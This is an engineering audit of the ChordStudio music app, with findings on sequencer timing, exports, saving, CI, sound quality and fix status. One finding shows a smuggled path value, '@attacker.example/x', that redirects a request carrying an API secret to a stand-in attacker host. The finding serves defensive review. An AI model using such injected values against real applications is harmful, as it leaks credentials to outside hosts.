# ChordStudio deep audit — 2026-09-23

Tree audited: branch `fix/audit-blockers-asan-tsan`, HEAD `a18bbe8` **plus** the uncommitted
working tree (24 modified files, ~2.3k lines, 16 untracked files). Static review of the native
engine, file I/O, bridge, CI and tests; web UI `typecheck` and `lint` were run on the working
tree (both clean). Native code was not compiled here (no Windows toolchain in reach).

**Verdict: needs work.** The correctness plumbing (RT publication, lock discipline, path guards)
is good. The two things a user actually ships — the drum groove and the exported file — are
wrong in ways no current test can see, and the "green" evidence is stale.

---

## Findings, worst first

### 1. The step sequencer silently drops hits whenever a step boundary lands on a block boundary
`DrumEngine::scheduleSteps` (`Source/audio/DrumEngine.cpp` ~570–600): when
`remaining == numSamples - cursor`, the loop advances `cursor` to `numSamples`, skips
`fireStep` because `cursor < numSamples` is false, and still advances the step index. The hit
is gone. A line-for-line simulation of the loop:

| SR / BPM / block | hits fired | hits expected |
|---|---|---|
| 48k / 120 / 256 (the tests' own config) | 81 | 86 — **downbeat lost every bar** |
| 48k / 120 / 512 | 166 | 171 |
| 48k / 100 / 480 | **1** | 134 — **sequencer is silent after the first hit** |
| 48k / 125 / 128 | **1** | 45 |
| 44.1k / 90 / 441 | 81 | 121 |

Two more timing defects in the same path:
- `render()` calls `drainTriggers` **before** `scheduleSteps`, so every sequencer hit is queued
  into `renderTriggers` after this block's drain and plays one block late (5–23 ms, buffer-
  dependent). The drums lag everything else by one buffer.
- In chain mode the loop `break`s at the pattern boundary and resets `samplesIntoStep = 0`,
  discarding the rest of the block — timing drifts at every chain transition.

**Fix:** schedule before drain (or fire directly at the computed offset), fire the boundary
step at offset 0 of the next block (`>=`/`<` fix), and carry the remainder across chain
switches. **Test:** J2 below. Nothing in `DrumTests.cpp` checks hit count or onset position.

### 2. Exports do not contain the drum pattern (except by accident)
`renderSequenceToWav` renders `drumEngine.render()` but never starts, resets or syncs the step
sequencer. Result: a full-mix WAV/MP3/AAC has drums only if the user left the pattern loop
running, starting at whatever step it was on, at `seqTempo` rather than the sequence tempo.
Stems (`soloChannelOverride >= 0`) exclude drums entirely, so there is no drum stem. The
comment "an export matches what you hear" is false for the drum machine.

**Fix:** during a bounce, reset the sequencer to step 0 at bar 1, drive it at `sequence.tempo`,
restore live state afterward; emit a drum stem. **Test:** J3.

### 3. "Save project" does not save the song
`AudioEngine::createProjectState` writes mixer, plugin and synth state only. Chords, sections,
key, tempo, generation settings, drum kit and patterns are not in `.cstudio`
(`docs/data-formats.md` confirms). There is also **no autosave** and **no unsaved-changes
prompt on quit** (`systemRequestedQuit`/`closeButtonPressed` just quit; grep finds no dirty
tracking). A user who saves a project, quits, and reopens gets an empty song on a configured
mixer. Readiness item V8 cannot pass as designed — this is missing features, not verification.

**Fix:** make `.cstudio` a container for composition + kit + mixer (bump `version` to 2; v1
still loads), add a dirty flag, a quit prompt and a timed autosave to `%APPDATA%`. **Test:** J4.

### 4. The "all green" evidence does not cover the code that will ship
- `build-asan` last ran **2026-09-21 23:38**, before `a18bbe8` ("MPC-parity drums & sampling",
  which rewrote DrumEngine/Sampler territory) and before the uncommitted work. ASan has never
  seen the current drum/sampler code.
- `build/Testing/Temporary/LastTest.log` (2026-09-23 03:28): `ctest` was run without `-C`;
  all 7 tests are `NOT_AVAILABLE` and `LastTestsFailed.log` lists all 7.
- `LastCoverageResults.log` (today 10:41): Debug `ChordProjectTests` hit **252 jasserts**
  and exited `0x80000003` (STATUS_BREAKPOINT) — the Debug suite does not complete. CI runs
  RelWithDebInfo, where `jassert` compiles out, so CI cannot see this.

**Fix:** find and resolve the jassert (run Debug `ChordProjectTests` under the VS debugger),
add a `ctest -C Debug` CI leg, rebuild `build-asan` from the tree being tagged.

### 5. CI will fail on the next push
`TheoryTests.cpp` now includes `music/ProgressionFactory.h`, and `ProgressionFactory.cpp` is
(a) **untracked** and (b) absent from the hand-written `g++` source list in the `core` job
(`.github/workflows/ci.yml` lines ~36–53). All three core legs (plain, TSan, ASan+UBSan) will
fail to link. Root cause: the same source list is maintained in three places (the
`chord_theory` target, per-test `target_sources` that recompile the same `.cpp` files, and the
CI `g++` lines). Make the core job build `chord_theory` via CMake without JUCE, or glob.

### 6. The coverage gate was weakened, not broadened
The working-tree `webui/vitest.config.ts` replaces the 95/95/90/95 floor on the bridge
contract files (`bridge.ts`, `mock.ts`, `drums.ts`, `errors.ts`) with a 65/60/50/65 global
floor. `bridge.ts` can now drop to near zero coverage and CI stays green. Keep the global
floor **and** per-file thresholds for those four files (Vitest supports glob keys in
`thresholds`).

### 7. Saving freezes the UI during an export and drops audio during playback
`createProjectState()` takes `renderLock` on the message thread. A bounce holds that lock for
the whole render, so Save (or Open) during an export freezes the UI until the export finishes;
the Save/Open handlers in `App.tsx` are not gated on `exporting`. During live playback the
audio callback's try-lock fails for the entire serialisation (including every plugin's
`getStateInformation`), producing an audible dropout on every save. Gate save/open on
`exporting`; serialise plugin state per slot rather than holding the graph for the whole
project.

### 8. Export can destroy the previous file and report success on a truncated one
`renderSequenceToWav` calls `outFile.deleteFile()` before the stream opens and ignores the
return value of every `writeFromAudioSampleBuffer`. A disk-full or failed render leaves the
old export deleted and reports "WAV rendered". Render to a temp file in the same folder,
check every write, then `moveFileTo`.

### 9. The native bridge exposes a secret-leaking fetch primitive
`RecourseBridge::request` builds `base + path` from a page-supplied `path` and attaches
`X-Api-Secret`. `path = "@attacker.example/x"` yields `http://127.0.0.1:3050@attacker.example/x`
— the secret goes to another host. The method is also unvalidated. Separately,
`CHORDSTUDIO_WEB_DEV` is honoured in release builds: any process that can set a user env var
can point the app at a remote page with the full native bridge (file writes, plugin loads).
Require `path` to start with `/` and contain no `@`, `\r`, `\n` or `//`; allowlist methods;
compile the dev-URL override out of release.

### 10. MIDI-learn races the MIDI thread, and hardware pads ride the message queue
`MidiMapper::applyLearn` mutates the map arrays on the message thread while
`MidiMapper::process` reads them on the MIDI thread — a data race TSan would flag, and no TSan
job builds `HardwareInputController`. Pad hits are marshalled with `callAsync` and pushed with
`sampleOffset 0`, so finger-drumming latency and jitter depend on how busy the WebView and
message thread are. For an "MPC-parity" drum machine, route pad note-ons from the MIDI thread
into a dedicated SPSC queue with a timestamp.

### 11. The tests prove "doesn't crash", not "sounds right"
Most of the new `ProjectTests` checks (85 → 199) are API guards and list-management checks.
The export tests check "non-silent and deterministic", not onset position, length, or plugin
delay compensation. The sequencer tests count triggers against loose lower bounds. The
Rompler (`SampleSource.cpp`, 1.3k lines of file parsing) is outside the ASan target set.
This is why findings 1 and 2 got through.

### 12. Hygiene that hides real diffs
`ProjectTests.cpp` and `ChordEngine.cpp` were converted LF → CRLF: the ProjectTests diff shows
1596 lines but has 318 real insertions (`git diff -w`). Add `.gitattributes` (`* text=auto`).
Tests write `chordstudio_test.mid` into the source root (`chord_drums` runs with
`WORKING_DIRECTORY` = source dir). `chordstudio-readiness.md` §0 still says HEAD `acbc67b` and
lists `tsan-app` as non-gating; it is gating in `ci.yml`.

**Solid:** `RtPublisher` + `RenderClock` reclamation is correct (including the
bounce-without-device case), the live/offline `renderLock` split is well reasoned, the
path guard is applied on save and load for every layer, the 114 native routes and the UI's
calls match one-to-one, and typecheck and lint pass on the working tree.

---

## Critical production jobs — the tests that prove each one works

Each test must fail on today's code where a finding applies, then pass after the fix.

| # | Job | Test that proves it | Fails today? |
|---|---|---|---|
| J1 | Generate a progression | Seeded golden test: fixed seed + settings → exact chord symbols, voicings, bass per section (exists in part; pin it as a golden file). | no |
| J2 | Drum groove plays in time | Parameterised sample-accuracy test: SR {44.1k, 48k, 96k} × block {64, 128, 256, 441, 480, 512, 1024} × BPM {90, 100, 120, 125, 140}. Render N bars into a buffer with a 1-sample impulse per pad; assert **hit count == expected** and **every onset == step × samplesPerStep** (±0 samples). Include chain mode across a pattern boundary and non-unit `stepDurationScale`. | **yes** (#1) |
| J3 | Export matches the song | Probe instrument that emits a 1-sample impulse per note-on. Sequence: notes at bar 1 beat 1 and bar 2 beat 1; drum kick on step 0. Assert WAV length == bars × spb + tail, onsets at 0 and exactly one bar later, kick at 0 **regardless of live sequencer state**. Repeat with a probe insert reporting 1000 samples latency: onsets unchanged. Repeat for stems: drum stem exists. | **yes** (#2) |
| J4 | Save → quit → reopen restores the song | Build a song (chords + kit + patterns + mixer + a probe plugin state), save, construct a fresh engine and controllers, load, re-export: WAV is byte-identical to the pre-save export. | **yes** (#3) |
| J5 | Live audio is real-time safe | Debug-only `operator new` hook that flags the audio thread; drive 10k callbacks while the message thread loads, removes, reorders plugins and publishes kits. Assert zero audio-thread allocations and zero lock waits. Run under ASan and TSan. (V7) | unknown |
| J6 | Untrusted files never crash | Table-driven malformed matrix (V5) plus libFuzzer targets under ASan+UBSan in the Linux core job for `XpmFile`, `DrumKitFile`, `ProgressionIo`, `MidiChordImport`, the WAV loader, `FMPatch::deserialize`, `ModConfig::deserialize`, Rompler `SampleSource`. | unknown |
| J7 | Third-party plugins are hosted safely | Build Rompler, host it inside `ChordProjectTests`: load, process, get/set state round-trip, remove while rendering (TSan). Keep pluginval strictness 5. | partial |
| J8 | Hardware controller works | TSan test: thread A drives `MidiMapper::process` at 1 kHz while thread B runs `startLearn`/`takeLearned`. Pad-latency test: timestamped pad note-on lands at the correct sample offset. | **yes** (#10) |
| J9 | UI ↔ native contract holds | Restore per-file 95% floors on the bridge files; unit-test `RecourseBridge` path validation with `@`, CRLF, absolute URL, `//host`. | **yes** (#6, #9) |
| J10 | Debug build is clean | CI leg: `ctest -C Debug` on Windows; any jassert fails the job. | **yes** (#4) |

### Order of work
1. #5 (unbreak CI), #4 (make evidence real) — hours.
2. #1 + J2, #2 + J3 — the product is audibly wrong until these land.
3. #3 + J4 — biggest user-facing data-loss risk.
4. #7, #8, #9, #10 with their tests.
5. Rebuild `build-asan` and the Debug tree from the commit you intend to tag, then re-run V1–V11.

---

# Part 2 — producer's audit (harmony, sampling, synthesis, groove)

Method: the pure-C++ core (`chord_theory` + `ProgressionFactory`, working tree) was compiled
with g++ 11 on the linked machine; `TheoryTests` passes (**555 checks, 0 failures**). Every
number below comes from probes that drive the real engine code (`ChordEngine::generate`,
`FMSynth`, `SignalsmithStretch`) or a line-for-line port of the algorithm (chopper, drum
resampler). 150–300 seeds per style, all built-in and CSV styles.

**Verdict: needs work.** The theory core is disciplined (no low-register mud, seeded
determinism, correct swing maths). What a beatmaker touches first — the bass line, a chopped
sample, a stretched loop, note repeat — is wrong in ways you hear on the first beat.

## P-findings, worst first

### P1. The bass line mostly doesn't play the root
`generateBassNoteWithMotion` (default `Pocket`) returns the **fifth** whenever the next root is
more than a whole step away, and a **chromatic approach note** when it is close. That single
note is then used as the chord's bass (`Melody.cpp` bass role, `playPad`, preview, critic):

| bass note held for the whole chord | share of 18,000 chords |
|---|---|
| root (or slash bass) | **21.2%** |
| fifth — every chord in 6/4 inversion | **66.1%** |
| non-chord chromatic approach tone | **12.7%** |

Bass mode 3 also arpeggiates `root + 4` (a major third) on **minor** chords.
**Fix:** the downbeat is the root/slash bass; the fifth or approach is a pickup on the last
subdivision before the change. Build the arpeggio from the chord's own intervals.

### P2. Time-stretched samples start 100–160 ms late and lose their tail
`applySampleEdit` calls `SignalsmithStretch::process()` once on the whole buffer. That API is
for streaming and leaves the stretcher's latency in the output. The library ships `exact()`
for whole-buffer offline work. Measured on a kick at sample 2000:

| ratio | `process()` (shipping) | `exact()` |
|---|---|---|
| 0.80 | onset **+104 ms** late | −4 ms |
| 1.25 | **+130 ms** | −6 ms |
| 2.00 | **+162 ms** | −18 ms (pre-ring) |

A stretched chop fires ~⅛ note late at 90 BPM, and the same length is cut off the end.
**Fix:** use `exact()`, and trim or compensate the pre-ring for percussive material.

### P3. The chopper can't chop a record
`detectSlices` marks a slice as a run of 512-sample RMS windows above `threshold × peak`, then
walks back from the loudest raw sample to the first sample under 12% of it. Port of the
algorithm, 8 hits 137 samples off-grid:

| source | threshold | slices | hits found | start error | audio kept |
|---|---|---|---|---|---|
| dry break | 0.50 (UI default) | 8 | 8/8 | **+24…+139 samples late** | **12%** |
| break over a sustained chord at −14 dB | 0.50 | **12** | 8/8 | up to **+2,769** | **9%** |
| same | 0.15 | 12 | **3/8** | up to −10,558 | 82% |

Three separate defects:
- The backtrack stops at the last waveform **zero crossing** before the peak, not at the
  onset, so the first cycle of every kick or snare is cut off.
- Slices end when the level falls below the threshold, so tails are cut, and the gaps between
  slices are thrown away. MPC chops **tile** the sample: each slice ends where the next begins.
- A level threshold can't separate a snare from a sustained pad or sample underneath it.
  That's the normal crate-digging case.

**Fix:** spectral-flux or high-frequency-energy onset detection, backtracking on a smoothed
envelope, slices that tile (end = next start), and optional grid chops (8/16/32 equal slices).

### P4. Every section ends with the same forced cadence
`enforceCadence` rewrites the last two chords of **every section**. Measured across 200 songs
per style in major: **100%** of sections end with that style's single cadence (`V7 > vi7`,
`IVmaj7 > Imaj7`, …). Intro, verse, hook and outro all land the same way. No 4- or 8-bar
section loops back into its own first chord, which is the basic hip-hop loop workflow.

The override also cancels tritone-sub resolutions: in jazz-leaning styles **~46%** of subs are
`bII7 → V7` (901 of 1,973 `Db7 → G7` in C), because the walk's `Db7 → C` was overwritten by
the cadence's `G7`.

**Fix:** cadence only at form boundaries the writer marks. Add a "loop" ending whose last chord
leads into bar 1 (turnaround). Treat a pending sub/secondary-dominant resolution as a
constraint on the cadence.

### P5. Minor keys are second-class, and most hip-hop is in minor
- `romanForOffset` names chords by the nearest **major-scale** degree and breaks ties toward
  the lower degree: bIII shows as **#II**, bVI as **#V**, bVII as **#VI**.
- In A minor the deceptive cadence (neo-soul's default) gives `E7 → Cmaj7` (9%),
  `E7 → Bm7b5` (8%), `E7 → Dm7` (6%). The minor deceptive target (`E7 → Fmaj7`) is missing
  from the candidate list `{vi7, vi, bVI, bVImaj7}` under minor naming, so the walk's chord
  stays.
- `positiveMod (v, m)` returns `… % 12` regardless of `m`. It's harmless today and wrong the
  day someone passes 7.

### P6. 37% of AI-suggested chords preview as a plain major triad
`parseChordSymbol` + `normalizeQuality` feed `Chord::intervals()`, which **silently** returns
`{0, 4, 7}` for any unknown quality. Of the 4,926 symbols in `tokenToChord.ts`, **1,805 (37%)**
fall back to a major triad. That includes minor qualities that then play a **major third**:
`m13`, `m7add11`, `m7add4`, `madd4`, `m+5`. Also `maj7+5`, `7+5`, `11`, `maj11`, `+`, `M`,
`maj`, `7(b13)`, `9b5`, `add9#11`, …

Normalizations that substitute wrong notes: `add11 → add9`, `madd11 → madd9`,
`7sus2 → 7sus4`. The `alt` spec contains the natural 5th and a perfect 11th (clashes with the
major 3rd); an altered dominant is 1-3-b7-b9-#9-#11-b13.
**Fix:** complete the quality table, return an error for unknown qualities, never guess.

### P7. Note repeat is not in time
`repeatTick` runs on a 100 Hz message-thread timer and sets `lastRepeatMs = now`, so each
interval rounds up to the next tick and the error accumulates. 1/16 at 92 BPM: 163 ms →
**170–172 ms (+4–5%)**. 1/32 and triplets are **+10–15%** slow. It isn't phase-locked to the
sequencer and it drifts off the grid within a bar. On an MPC, note repeat is sample-locked to
the grid.
**Fix:** generate repeats in `DrumEngine::scheduleSteps` on the audio clock while pads are
held.

### P8. The drum sampler resamples with linear interpolation, no band-limiting
`readInterpolated` is two-point linear. For a 44.1 kHz one-shot played at 48 kHz, the images
land at **−25 dB** for 8 kHz content and **−16 dB** for 12 kHz. The top end also droops about
**2 dB at 12 kHz and 4 dB at 16 kHz**. Hats and cymbals sound grainy and dull, and pitching
up makes it worse. The Rompler in the same repo already has mip-mapped, band-limited
Catmull-Rom (`SampleReader::read`). Put that reader in the drum `Sampler`.

### P9. FM synth: clicks on repeated bass notes, aliasing up top
- Retriggering a held key resets `v.ramp = 0` and restarts the chip, so the output jumps.
  Largest sample step at the retrigger vs. steady state: **BASS 1 ×6.8, MOOG BASS ×18**
  (JUNO PAD ×3). Repeated 808-style bass notes and overlapping common tones (ballad gates of
  120–160%) click.
- ~~2× oversampling with a 31-tap half-band whose cutoff sits exactly at host Nyquist (−6 dB
  there). Inharmonic energy vs. harmonic: **SYN LEAD −71 dB at C5 → −27 dB at C7;
  E.PIANO −72 → −21 dB**. That's audible aliasing in the top two octaves.~~
  **Correction (fix pass):** the inharmonic figures are real, but they are not aliasing.
  Going to 4× oversampling left them unchanged. The energy comes from the patches' own
  inharmonic operator ratios and from window leakage in the measurement. The half-band
  weakness is real but smaller than claimed. It was replaced by a 96-tap Kaiser decimator at
  2×. The retrigger click was the audible problem, and it is fixed.

**Fix:** on retrigger, crossfade or restart the envelope from the current level. ~~Use a longer
half-band with its transition below 0.23 and ≥80 dB stopband, or 4× oversampling for
feedback-heavy algorithms.~~ (See the correction above.)

### P10. Integer BPM everywhere
`Sequence::tempo` and `EngineSettings::tempo` are `int`. Sampled loops are rarely whole-number
BPM: a loop at 87.35 played at 87 drifts **~0.35 s over 32 bars**. The drum engine's
`seqTempo` is already a `double`; carry that through composition, export and MIDI (the MIDI
tempo meta event is already in µs).

### P11. The groove grid is too coarse for modern drums
16ths only (`samplesPerStepFor = … / 4`), at most 64 steps. There are no 32nds, no triplets
(hi-hat rolls), and no per-step or per-pad nudge. `pitch/volume/pan/offsetRandom` and
`velocityToPitch`/`velocityToFilter` are imported but not rendered, so there's no
humanisation on the drum side.

### P12. Stacked pan laws
Each voice applies cos/sin pad pan, then `DrumEngine::render` applies cos/sin channel pan
again. A centred pad on a centred channel lands at **−6 dB**; a hard-panned pad at −3 dB. Panned
percussion is 3 dB louder than the centred kick and snare, and the drum bus comes in 6 dB
under the samples. Use one pan law per stage, or balance instead of pan for stereo sources.

### P13. "MPC parity" is MPC import
About 30 `.xpm` fields round-trip but are never rendered. These include:
- pitch envelope — **the 808 glide**
- LFOs
- velocity → filter / pitch / attack / pan
- simultaneous-play pads and mute targets (only `muteGroup` chokes)
- keygroup `rootNote`/`keyTrack`/`lowNote`/`highNote`
- warp / stretch, randomisation, sends, and the MPC `Offset`

An imported MPC kit won't sound like it did on the MPC. Either render the high-value ones
(pitch env, velocity → filter, simult, keytrack) or call it "MPC kit import" in the docs.

Smaller:
- Voicing candidates are root-anchored at one octave, with no inversions. The top voice moves
  about 5 semitones per change and leaps more than a fifth 16–24% of the time. Smooth comping
  needs inversions and octave shifts in the candidate set.
- A choke lands at the start of the block, not at the new hit's sample offset.
- The TheoryTests output still prints artist names ("Steely Dan", "D'Angelo") even though the
  aliases were retired from live IDs.

**What's solid:**
- No low-register mud: 0% low-interval violations across 540k chords.
- Seeded determinism holds.
- Swing is correct: the off-16th is delayed, and 0.5 = 75%.
- Voice stealing in the FM synth is click-free.
- The Rompler's resampler is properly band-limited.
- The tritone-sub and secondary-dominant resolver is right whenever the cadence doesn't
  overwrite it.

## Musical acceptance tests (add to J1–J10)

Each fails on today's code.

| # | Test | Pass bar |
|---|---|---|
| M1 | Bass root: generate 100 seeds × every style; bass pitch class on each chord's downbeat == root or slash bass | ≥ 98% (today 21%) |
| M2 | Stretch alignment: kick at a known onset, ratios 0.5–2.0 | onset ±2 ms of `onset × ratio`; output length exact (today +104…+162 ms) |
| M3 | Chopper: synthetic break over a sustained pad, hits off-grid | every hit found within ±64 samples; slices tile with no gaps (today +24…+2,769, 9–21% kept) |
| M4 | Cadence variety and loopability: per song, sections flagged "loop" end on a chord that leads into their own bar 1; not all sections share one ending | today 100% identical |
| M5 | Minor-key labels: bIII/bVI/bVII spelled with flats; deceptive in minor resolves V → VI | today #II/#V/#VI, V → III/ii/iv |
| M6 | Symbol table: every `tokenToChord` symbol parses to its expected pitch-class set, and unknown qualities are an error | 0 silent fallbacks (today 1,805) |
| M7 | Note repeat: held pad at 1/16, 1/32, 1/16T at 87.35 BPM; onsets land on grid samples | ±0 samples (today +4…+15% per interval) |
| M8 | Drum resampler: 44.1k → 48k, 0/+7/+12 st, tones ≤ 16 kHz | images ≤ −60 dB, droop ≤ 0.5 dB (today −16 dB / 4 dB) |
| M9 | Synth retrigger: every factory patch, repeated held note | max step at retrigger ≤ 1.5× steady state (today up to ×18) |
| M10 | ~~Synth aliasing: factory patches at C6/C7~~ | withdrawn: the measured inharmonic energy is not aliasing (see the P9 correction) |
| M11 | Pan law: centred vs. hard-panned pad, equal power | ±0.5 dB (today 3 dB apart) |
| M12 | Fractional tempo: 87.35 BPM, 32 bars | export length and MIDI tempo exact |

### Order of work (musical)
P1 (bass), P2 (stretch → `exact()`), P6 (symbol table) are small, contained fixes with
outsized audible impact — do them with M1/M2/M6 first. Then P7 + part 1's #1 together (both
are "move drum timing onto the audio clock"). Then P3, P4/P5, P8, P9.

---

# Part 3 — fix status (2026-09-23, working tree, uncommitted)

Every fix below landed with a test that failed first, except where the row says otherwise.
The tests ran on Linux (GCC, JUCE 8.0.14 from the local checkout) against the working tree.

| Suite | Result |
|---|---|
| `ChordTheoryTests` (+ `MusicalAcceptanceTests`) | 576 checks, 0 failures |
| `ChordDrumTests` (+ `MpcParityTests`) | 298 checks, 0 failures (Release and Debug) |
| `ChordProjectTests` (+ `ProjectAcceptanceTests`) | 211 checks, 0 failures (Release and Debug) |
| `ChordMidiTests` / `RtPublisherTests` | 75 / 13, 0 failures |
| Web UI | `typecheck` and `lint` clean; 169 Vitest tests; per-file coverage floors pass |

**Not verified here:**
- The MSVC/Windows build and the Windows CI legs, including the new Debug leg.
- The app at runtime: the UI and audio were not checked by hand.
- pluginval.

## Part 1 findings

| # | Status | Evidence |
|---|---|---|
| 1 | **Fixed.** Steps are scheduled from 960-PPQ tick windows, sample-exact. Tick round-off is snapped, so a step exactly on a block edge fires once. Chains switch on the exact sample. | `MpcParityTests` (sequencing, swing, triplets, nudge, chain, fractional tempo); J3 exact onsets |
| 2 | **Fixed.** A bounce plays the pattern or chain from bar 1 at the song tempo and stops it at the song end (it had looped into the tail). Drums are delay-compensated with the tracks. Stem export has a Drums stem. | J3 (onsets exactly 0 / 24000 / 48000; drum stem; track stem; transport restored) |
| 3 | **Fixed.** Project v2 stores `<song>` and a `<kit>` file. Also added: dirty flag, quit prompt, autosave, crash recovery. | J4 (SongFile round-trip; hostile input rejected). The full byte-identical re-export after reopen is not automated. |
| 4 | **Partly fixed.** The Debug `ChordProjectTests` failures reproduced on Linux: 296 JUCE assertions. The causes were a test harness with no MessageManager, and render asserts that compared block size with the current buffer size rather than the prepared capacity. That second cause fired after every short final bounce block. A stereo-narrowed instrument buffer was also passed to multi-out plugins. All are fixed, and Debug now shows 0 assertions. Test targets build with `JUCE_LOG_ASSERTIONS=1`, and `tests/AssertionCounter.h` fails a suite on any assertion in any configuration. CI adds a Debug leg. | Debug runs: 0 assertions. The Windows leg is unverified. |
| 5 | **Fixed.** The core CI job compiles `ProgressionFactory.cpp` and `MusicalAcceptanceTests.cpp`. | The CI job itself has not run. |
| 6 | **Fixed.** A global floor plus per-file 95/90/90/95 floors on `bridge.ts`, `mock.ts`, `drums.ts` and `errors.ts`. | `vitest run --coverage` passes |
| 7 | **Partly fixed.** Save and Open are refused (host) and disabled (UI) while an export runs. **Open:** a save during live playback still holds the graph lock for the whole serialisation. | `ChainPanel` test |
| 8 | **Fixed.** Rendering goes to a `TemporaryFile`. Every write is checked, and the target is replaced only on success. | J3 "a render that fails leaves the existing file untouched" |
| 9 | **Fixed.** Recourse methods are allowlisted. Paths must be relative with no `@`, CR/LF or `//`. The dev URL works only in Debug builds and only for localhost. | Syntax-checked only; no Recourse unit test was run here. |
| 10 | **Fixed.** `MidiMapper` edits are copy-and-swap under a spin lock. Hardware pads go into the drum engine's MIDI-thread queue with sample offsets. Note repeat runs on the audio clock. | `MpcParityTests` (note repeat). No TSan run here. |
| 11 | **Addressed.** The tests now check onsets, lengths, latency, pan law, resampler images and musical properties. | This part |
| 12 | **Fixed.** `.gitattributes` added. Tests write scratch files to the temp directory. The readiness doc is updated. | — |

## Part 2 findings

| # | Status | Measured after the fix |
|---|---|---|
| P1 | **Fixed.** The bass plays the root or slash bass on the downbeat, with an optional pickup. | M1: bass on root 100% |
| P2 | **Fixed.** `stretch.exact()` | M2: onset and length aligned |
| P3 | **Fixed.** Chop modes are Threshold (pre-emphasised onset detection, slices tile), Regions, BPM and Manual. | `MpcParityTests` chop |
| P4 | **Fixed.** Cadence only on Chorus, Bridge and the last section; half cadence on Pre-Chorus; turnarounds elsewhere. | M4: about 5 distinct endings per song; loops lead into bar 1 |
| P5 | **Fixed.** Flat numerals; minor deceptive resolution goes to bVI. | M5 |
| P6 | **Fixed.** Strict symbol parser, alias map and quality grammar. | M6: 0 of 4,926 vocabulary symbols unknown |
| P7 | **Fixed.** Note repeat on the audio clock, including 1/32T. | `MpcParityTests` note repeat (exact samples) |
| P8 | **Fixed.** Kaiser windowed-sinc, 48 taps, with 2× mip levels. Exact at unity rate. | `MpcParityTests` resampler |
| P9 | Retrigger click **fixed**: every factory patch at or below ×1.0 of steady state. Aliasing claim **withdrawn** (see the correction). | M9 |
| P10 | **Fixed.** Tempo is a `double` end to end. The UI takes decimal BPM. | `MpcParityTests` fractional tempo; `ControlBar` test |
| P11 | **Fixed.** Time Correct 1/8 to 1/32T; 128 steps; per-step nudge; humanize and velocity modulation rendered. | `MpcParityTests` |
| P12 | **Fixed.** Constant power for mono pads, balance for stereo pads, balance for channel pan. | `MpcParityTests` pan law |
| P13 | **Fixed** for the high-value parameters: pitch envelope, LFO, velocity modulation, simult and mute targets, keytrack, offset, glide, sends, randomization. All are exposed in the drums panel. Warp, aftertouch and envelope curve shapes are still round-trip only (documented). | `MpcParityTests` |

**Smaller items:**
- Voicings now include inversions and ±12 octave shifts. Comping top-voice motion averages about 1.2 to 3 semitones, and 4.9 for gospel.
- Chokes land on the new hit's sample offset.
